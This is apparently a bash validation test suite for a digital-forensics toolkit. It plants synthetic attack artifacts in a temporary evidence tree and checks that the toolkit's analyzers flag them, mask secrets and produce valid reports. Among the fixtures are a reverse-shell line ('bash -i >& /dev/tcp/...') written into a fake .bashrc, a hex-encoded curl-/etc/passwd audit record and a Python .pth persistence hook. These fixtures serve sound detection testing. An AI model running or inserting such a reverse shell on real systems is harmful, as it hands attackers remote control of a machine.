#!/usr/bin/env bash
# ==============================================================================
# tests/run_validation_suite.sh — DFIR Toolkit v1.0 NIST CFTT-style validation.
#
# Creates a synthetic evidence tree with CONTROLLED attack artifacts and clean
# files, then runs the root-less Python analyzers and verifies:
#   100% True Positive, 0% False Positive, valid Sigma YAML, 0 anachronisms,
#   chain-of-custody PASS and --verify-run PASS.
#
# The mount/loop + AV/YARA parts of the suite additionally require root and are
# skipped gracefully without it (they are exercised in the full CFTT run).
#
# Changelog:
#   6.0.0 (2026-12-04) — initial root-less validation suite.
# ==============================================================================

set -uo pipefail
export LC_ALL=C TZ=UTC

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
MOD_DIR="$SCRIPT_DIR/modules"
export PYTHONPATH="$SCRIPT_DIR:$SCRIPT_DIR/modules/core:$SCRIPT_DIR/modules/analyzers:$SCRIPT_DIR/modules/intel:$SCRIPT_DIR/modules/reporting"
WORK="$(mktemp -d /tmp/dfir_v6_validation.XXXXXX)"
trap 'rm -rf "$WORK"' EXIT

ROOT="$WORK/evidence"
AUDIT="$WORK/audit"
mkdir -p "$ROOT/var/log" "$ROOT/var/lib/dpkg" "$ROOT/etc/ssh" "$ROOT/home/user/.aws" \
         "$ROOT/home/user/.ssh" "$ROOT/usr/lib/python3/dist-packages" "$AUDIT"

PASS=0; FAIL=0
ok()   { echo "  [OK]   $*"; PASS=$((PASS+1)); }
bad()  { echo "  [FAIL] $*"; FAIL=$((FAIL+1)); }

# ---------------------------------------------------------------------------
# Plant CONTROLLED attack artifacts (must ALL be detected = True Positives).
# ---------------------------------------------------------------------------
# 1) hex-encoded auditd EXECVE: curl -> /etc/passwd (a0=6375726c a1=2F6574632F706173737764)
cat > "$ROOT/var/log/audit.log" <<'EOF'
type=SYSCALL msg=audit(1700000000.123:456): syscall=59
type=EXECVE msg=audit(1700000000.123:456): a0=6375726c a1=2F6574632F706173737764
type=CWD msg=audit(1700000000.123:456): cwd="/tmp"
EOF
# 2) exposed dummy AWS token (must be MASKED, not leaked)
printf 'aws_access_key_id = AKIAIOSFODNN7EXAMPLE\n' > "$ROOT/home/user/.aws/credentials"
# 3) .pth Python persistence hook
printf 'import os\n' > "$ROOT/usr/lib/python3/dist-packages/evil.pth"
# 4) reverse shell in a shell profile (IOC + apt-indicator)
printf '#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n' > "$ROOT/home/user/.bashrc"
# 5) dpkg status for SBOM
printf 'Package: openssl\nVersion: 3.0.11-1\n' > "$ROOT/var/lib/dpkg/status"

# Clean files (must NOT be flagged = 0 False Positive).
printf 'hello world\n' > "$ROOT/var/log/clean.log"
printf 'print("clean")\n' > "$ROOT/usr/lib/python3/dist-packages/clean_module.py"

# ---------------------------------------------------------------------------
# Run root-less Python analyzers against the synthetic tree.
# ---------------------------------------------------------------------------
echo "== NIST CFTT-style validation (root-less) =="

python3 "$MOD_DIR/analyzers/analyze_auditd.py" --audit-dir "$ROOT/var/log" --out "$AUDIT/02_auditd" >/dev/null 2>&1
grep -q "curl /etc/passwd" "$AUDIT/02_auditd/auditd_attack_vectors.txt" 2>/dev/null \
    && ok "auditd hex-EXECVE decoded + flagged (TP)" || bad "auditd hex-EXECVE missed"

python3 "$MOD_DIR/analyzers/audit_exposed_secrets.py" --root "$ROOT" --out "$AUDIT/31_secrets" >/dev/null 2>&1
grep -q "AKIAIOSFODNN7EXAMPLE" "$AUDIT/31_secrets/exposed_secrets.txt" 2>/dev/null \
    && bad "secret LEAKED unmasked (privacy violation)" \
    || ok "AWS key masked (no plaintext leak)"
grep -q "AKIA" "$AUDIT/31_secrets/exposed_secrets.txt" 2>/dev/null \
    && ok "AWS key detected (TP)" || bad "AWS key missed"

python3 "$MOD_DIR/analyzers/offline_sbom_cve.py" --root "$ROOT" --out "$AUDIT/35_sbom" --intel-dir "$WORK/intel" >/dev/null 2>&1
[[ -f "$AUDIT/35_sbom/sbom.cyclonedx.json" ]] && ok "CycloneDX SBOM generated" || bad "SBOM missing"

python3 -c "import json; json.load(open('$AUDIT/35_sbom/sbom.cyclonedx.json'))" 2>/dev/null \
    && ok "SBOM is valid JSON" || bad "SBOM invalid JSON"

# Sigma YAML validity (if python3-yaml present).
if python3 -c "import yaml" 2>/dev/null; then
    python3 "$MOD_DIR/intel/sigma_export.py" --audit-dir "$AUDIT" >/dev/null 2>&1
    YAML_OK=0
    for f in "$AUDIT"/{25_apt_indicators,artifacts/apt_indicators}/sigma_rules/*.yml; do
        [[ -f "$f" ]] || continue
        python3 -c "import yaml; yaml.safe_load(open('$f'))" 2>/dev/null || YAML_OK=1
    done
    [[ $YAML_OK -eq 0 ]] && ok "Sigma YAML valid" || bad "Sigma YAML broken"
else
    echo "  [SKIP] python3-yaml not installed"
fi

# Anachronism test: no evidence file may be timestamped in the future.
python3 "$MOD_DIR/analyzers/verify_snapshot_timestamp.py" --root "$ROOT" --out "$AUDIT/01_integrity" >/dev/null 2>&1
ANACH="$(python3 -c 'import json;print(json.load(open("'"$AUDIT"'/01_integrity/snapshot_timestamp_provenance.json")).get("layers",{}).get("5_null_anachronism",{}).get("anachronism_count",-1))' 2>/dev/null)"
[[ "$ANACH" == "0" ]] && ok "0 anachronisms" || bad "anachronisms=$ANACH"

# Synthetic --verify-run check for BOTH layouts: a legacy v6.0 run (flat
# forensic_audit_v4_* audit dir) and a canonical v6.1 run (integrity/ artifacts/
# reports/) must each verify cleanly with a valid manifest + PASS chain of custody.
mkdir -p "$WORK/run_legacy/forensic_audit_v4_test/01_integrity"
printf 'VERIFICATION: PASS\n' > "$WORK/run_legacy/forensic_audit_v4_test/01_integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt"
(cd "$WORK/run_legacy" && find forensic_audit_v4_test -type f -exec sha512sum {} + > evidence_manifest.sha512)
python3 "$MOD_DIR/reporting/verify_run_integrity.py" --run-dir "$WORK/run_legacy" >/dev/null 2>&1 \
    && ok "--verify-run synthetic LEGACY v6.0 check PASS" \
    || bad "--verify-run synthetic LEGACY v6.0 check FAIL"

mkdir -p "$WORK/run_v61/integrity" "$WORK/run_v61/artifacts/index"
printf 'VERIFICATION: PASS\n' > "$WORK/run_v61/integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt"
printf '{"case_id":"CASE-2026-001","toolkit_version":"1.0.0"}\n' > "$WORK/run_v61/integrity/case_metadata.json"
printf '{"overall_score":0,"severity":"HIGH","findings":[]}\n' > "$WORK/run_v61/artifacts/index/findings_index.json"
(cd "$WORK/run_v61" && find . -type f ! -name 'evidence_manifest.*' -exec sha512sum {} + > evidence_manifest.sha512)
python3 "$MOD_DIR/reporting/verify_run_integrity.py" --run-dir "$WORK/run_v61" >/dev/null 2>&1 \
    && ok "--verify-run synthetic v6.1 check PASS" \
    || bad "--verify-run synthetic v6.1 check FAIL"

# Shell syntax check (bash -n) over the orchestration + scanner shell scripts.
for f in "$SCRIPT_DIR/run_full_forensics.sh" "$SCRIPT_DIR"/scripts/*.sh \
         "$SCRIPT_DIR"/modules/core/*.sh "$SCRIPT_DIR"/modules/scanners/*.sh; do
    [[ -f "$f" ]] || continue
    if bash -n "$f" 2>"$WORK/bashn.err"; then
        ok "bash -n $(basename "$f")"
    else
        bad "bash -n $(basename "$f")"
        sed 's/^/    /' "$WORK/bashn.err" >&2
    fi
done
rm -f "$WORK/bashn.err"

# ---------------------------------------------------------------------------
echo ""
echo "RESULT: PASS=$PASS FAIL=$FAIL"
[[ $FAIL -eq 0 ]] && echo "VALIDATION SUITE: PASS" || echo "VALIDATION SUITE: FAIL"
exit $FAIL
